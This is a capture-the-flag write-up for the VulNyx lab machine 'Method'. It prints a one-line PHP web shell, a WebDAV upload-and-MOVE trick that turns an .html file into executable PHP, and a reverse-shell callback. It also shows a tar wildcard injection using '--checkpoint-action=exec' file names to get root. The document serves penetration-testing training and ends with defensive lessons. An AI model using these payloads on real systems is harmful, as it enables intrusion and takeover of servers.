# VulNyx Write-Up: Method

| Field      | Details                              |
|------------|--------------------------------------|
| Platform   | [VulNyx](https://vulnyx.com/)        |
| Machine    | Method                               |
| OS         | Linux (Debian 11 — bullseye)         |
| Target IP  | `10.0.0.79`                          |
| Author     | Samurai                              |
| Date       | December 17, 2026                    |

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Enumeration — Web & WebDAV](#2-enumeration--web--webdav)
3. [Initial Access — WebDAV Upload & `MOVE` Method Bypass](#3-initial-access--webdav-upload--move-method-bypass)
4. [Privilege Escalation — `tar` Wildcard Injection](#4-privilege-escalation--tar-wildcard-injection)
5. [Summary](#5-summary)

---

## 1. Reconnaissance

Initial port discovery was performed with **RustScan**, followed by detailed service and version enumeration with **Nmap**:

```bash
nmap -A 10.0.0.79 -Pn -T4 -p22,80 -oN nmap.out
```

**Open Ports:**

| Port  | Service | Version / Notes                                  |
|-------|---------|--------------------------------------------------|
| 22    | SSH     | OpenSSH 8.4p1 Debian 5+deb11u7 (protocol 2.0)    |
| 80    | HTTP    | `lighttpd/1.4.59` — Title: `Welcome page`        |

The target resolved to `method.localdomain` (`10.0.0.79`). With only SSH and HTTP exposed, enumeration focused on the web server.

---

## 2. Enumeration — Web & WebDAV

### 2.1 — Directory Enumeration

Web directory brute-forcing was performed with **feroxbuster**:

```bash
feroxbuster -u http://10.0.0.79/
```

**Notable Results:**

| Status | Path       | Redirect / Notes                       |
|--------|------------|----------------------------------------|
| 200    | `/`        | Default welcome page                   |
| 301    | `/webdav`  | Redirects to `http://10.0.0.79/webdav/`|

### 2.2 — WebDAV Method Enumeration

Connecting to `/webdav` with **cadaver** showed an empty directory, though uploading a `.out` file directly failed with `403 Forbidden`:

```bash
cadaver http://10.0.0.79/webdav
```

```text
dav:/webdav/> ls
Listing collection `/webdav/': collection is empty.
dav:/webdav/> put nmap.out
Uploading nmap.out to `/webdav/nmap.out':
Progress: [=============================>] 100.0% of 1441 bytes failed:
403 Forbidden
```

Checking supported HTTP methods with **curl** and Nmap's `http-webdav-scan` script confirmed WebDAV was enabled with dangerous methods allowed:

```bash
curl -X OPTIONS http://10.0.0.79/webdav/ -v
```

```bash
nmap -p80 --script http-webdav-scan --script-args http-webdav-scan.path='/webdav/' 10.0.0.79
```

**Allowed Methods:**

```text
PROPFIND, DELETE, MKCOL, PUT, MOVE, COPY, PROPPATCH, LOCK, UNLOCK, OPTIONS, GET, HEAD, POST
```

A `PROPFIND` request confirmed `/webdav/` was accessible as a WebDAV collection:

```bash
curl -X PROPFIND http://10.0.0.79/webdav/ -H "Depth: 1" -s | xmllint --format -
```

---

## 3. Initial Access — WebDAV Upload & `MOVE` Method Bypass

### 3.1 — Uploading and Renaming a PHP Web Shell

Although uploading arbitrary extensions like `.out` was blocked (`403 Forbidden`), `.html` uploads were permitted. With the WebDAV `MOVE` method enabled, a PHP payload could be uploaded as `.html` and then renamed to `.php`.

**Step 1** — Create a minimal PHP web shell with an `.html` extension:

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.html
```

**Step 2** — Upload `shell.html` using `cadaver`:

```bash
cadaver http://10.0.0.79/webdav
```

```text
dav:/webdav/> put shell.html
Uploading shell.html to `/webdav/shell.html':
Progress: [=============================>] 100.0% of 31 bytes succeeded.
dav:/webdav/> exit
```

**Step 3** — Use the `MOVE` method to rename `shell.html` to `shell.php`:

```bash
curl -X MOVE http://10.0.0.79/webdav/shell.html -H "Destination: http://10.0.0.79/webdav/shell.php"
```

**Step 4** — Verify remote code execution:

```bash
curl 'http://10.0.0.79/webdav/shell.php?cmd=whoami'
# www-data
```

### 3.2 — Reverse Shell

A PHP reverse shell (`rev.php`, based on the Pentestmonkey PHP reverse shell) was uploaded and triggered while listening on port `1337`:

```bash
rlwrap nc -nvlp 1337
```

```text
connect to [10.0.0.165] from (UNKNOWN) [10.0.0.79] 39344
Linux method 5.10.0-45-amd64 #1 SMP Debian 5.10.259-1 (2026-07-02) x86_64 GNU/Linux
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The shell was upgraded to an interactive TTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

System enumeration confirmed **Debian GNU/Linux 11 (bullseye)** (`5.10.0-45-amd64`).

---

## 4. Privilege Escalation — `tar` Wildcard Injection

### 4.1 — Identifying the Backup Archive

Enumerating `/var/backups` revealed a root-owned archive, `webdav.tgz`:

```bash
ls -la /var/backups
```

```text
-rw-r--r--  1 root root 345144 Dec 17 15:18 webdav.tgz
```

Copying the archive to `/tmp` and listing its contents showed that it periodically archives the contents of the `webdav` directory:

```bash
cp /var/backups/webdav.tgz /tmp/
tar -tzvf /tmp/webdav.tgz
```

```text
drwxr-xr-x www-data/www-data 0 2026-12-17 14:20 DavTestDir_odGeBMYBU1n82_w/
-rw-r--r-- www-data/www-data 26 2026-12-17 14:20 DavTestDir_odGeBMYBU1n82_w/davtest_odGeBMYBU1n82_w.html
-rwxrwxrwx www-data/www-data 1858029 2026-12-16 03:23 linpeas.sh
-rw-r--r-- www-data/www-data    5492 2026-12-17 14:34 rev.php
-rw-r--r-- www-data/www-data      31 2026-12-17 14:22 shell.php
drwxr-xr-x www-data/www-data       0 2026-12-17 14:06 testdir_renamed/
```

Because `www-data` has write permissions inside the `webdav` directory and `root` archives it with `tar` using a wildcard (`*`), filenames starting with `--` are interpreted by `tar` as command-line flags.

### 4.2 — Exploiting `tar` Checkpoints

**Step 1** — Copy the payload script `shell.sh` (setting the SUID bit on `/bin/bash`) into the `webdav` directory:

```bash
cp /tmp/shell.sh .
```

**Step 2** — Create the `tar` checkpoint option files:

```bash
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

```bash
ls -la
```

```text
-rw-rw-rw- 1 www-data www-data       0 Dec 17 15:24 '--checkpoint-action=exec=sh shell.sh'
-rw-rw-rw- 1 www-data www-data       0 Dec 17 15:24 '--checkpoint=1'
...
-rwxrwxrwx 1 www-data www-data      29 Dec 17 15:23  shell.sh
```

**Step 3** — Once the scheduled `tar` backup ran as `root`, `shell.sh` executed and `/bin/bash` received the SUID bit, allowing a root shell via `/bin/bash -p`.

---

## 5. Summary

| Phase                | Technique                                                        | Result                              |
|----------------------|------------------------------------------------------------------|-------------------------------------|
| Recon                | RustScan & Nmap service scan                                     | Ports `22` (SSH), `80` (lighttpd)   |
| Enumeration          | `feroxbuster`, `cadaver`, `curl OPTIONS`, `http-webdav-scan`     | `/webdav/` found; `PUT` & `MOVE` allowed |
| Initial Access       | Upload PHP payload as `.html`, rename to `.php` via `MOVE`       | RCE & reverse shell as `www-data`   |
| Privilege Escalation | `tar` wildcard injection (`--checkpoint-action`) on `webdav.tgz` | SUID `/bin/bash` → `root` shell     |

### Key Takeaways

- **WebDAV `MOVE` bypasses naive extension filters.** Restricting `PUT` to harmless extensions such as `.html` is ineffective if `MOVE` or `COPY` remains enabled, allowing attackers to rename uploaded files to executable extensions like `.php`.
- **Wildcard `tar` jobs in user-writable directories lead to root execution.** When a privileged backup script runs `tar` with `*` inside a directory writable by a lower-privileged user, filenames such as `--checkpoint=1` and `--checkpoint-action=exec=...` are parsed as flags. Always pass `--` before file arguments or avoid wildcards on untrusted directories.
